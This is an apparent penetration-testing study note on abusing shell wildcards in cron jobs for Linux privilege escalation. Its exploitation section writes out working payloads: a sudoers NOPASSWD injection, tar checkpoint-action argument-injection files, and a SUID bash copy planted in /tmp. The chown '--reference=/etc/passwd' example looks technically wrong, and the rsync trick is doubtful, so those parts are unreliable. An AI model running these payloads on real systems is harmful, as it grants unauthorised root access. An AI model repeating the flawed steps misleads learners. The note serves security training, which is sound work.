---
tags:
  - cpts
  - penetration-testing
  - wildcard-abuse
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# Wildcard Abuse

> **🎯 Objective:** Understand and exploit the use of wildcard characters in scripts and cron jobs for privilege escalation.

---

## 📋 Overview

Wildcard characters (`*`, `?`, `[]`) interpreted by shell can be abused to inject command arguments in scripts and cron jobs, leading to privilege escalation. This technique is particularly effective when used with commands like `tar` and `rsync`.

**Key Concepts:**
- Wildcard Characters
- tar Command Abuse
- rsync Abuse
- chown Abuse

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
grep -r "tar.*\*" /etc/cron* /opt/ /usr/local/ 2>/dev/null
grep -r "rsync.*\*" /etc/cron* /opt/ /usr/local/ 2>/dev/null
cat /etc/crontab | grep "\*"
```

### Service-Specific Enumeration

| File/Artifact | Why It Matters |
|---|---|
| `/etc/crontab` | Contains cron jobs that may use wildcards |
| `*.sh` in `/opt`, `/usr/local` | Scripts using tar or rsync with wildcards |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> tar | rsync | chown | wildcard | *
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Cron jobs with wildcards | Allows arbitrary command execution | High |
| Scripts using tar or rsync with wildcards | Enables privilege escalation | Medium |

### Misconfiguration Checklist
- [ ] Cron jobs containing `*` in arguments
- [ ] Scripts using `tar` or `rsync` with wildcard patterns

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: tar Command Abuse
```bash
# Create malicious script
echo 'echo "user ALL=(root) NOPASSWD: ALL" >> /etc/sudoers' > root.sh

# Create argument injection files
echo "" > "--checkpoint-action=exec=sh root.sh"
echo "" > --checkpoint=1

# Wait for cron execution and check sudo privileges
sudo -l
```

### Attack Vector 2: rsync Abuse
```bash
# Vulnerable: rsync -av * /backup/
echo "" > "-e sh payload.sh"
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > payload.sh
```

### Attack Vector 3: chown Abuse  
```bash
# Vulnerable: chown root:root *
echo "" > "--reference=/etc/passwd"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```

### Persistence & Lateral Movement
```bash
cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash
```

---

## 🗺️ Exam Mental Model

```text
Wildcard Abuse -> tar Command -> Cron Job with Wildcard -> Exploit by Creating Argument Injection Files
```

> [!SUCCESS] Wildcard Abuse Rule of Thumb
> Look for cron jobs and scripts using `tar` or `rsync` with wildcards to exploit.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Cron jobs with wildcards | Monitor cron logs for suspicious patterns | Restrict wildcard usage in cron jobs |
| Scripts using tar or rsync with wildcards | Audit scripts and cron files regularly | Use strict file permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Wildcard characters can be abused to inject command arguments.
> 2. Common targets are `tar` and `rsync`.
> 3. Timing is critical for successful exploitation.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[Cron Jobs & Scheduled Tasks]]
- [[File Permissions]]

---

## 🧪 Practice

- [ ] HTB Room: Wildcard
- [ ] CTF Challenge: Cron Job Exploitation
- [ ] Reproduce exploit manually without tools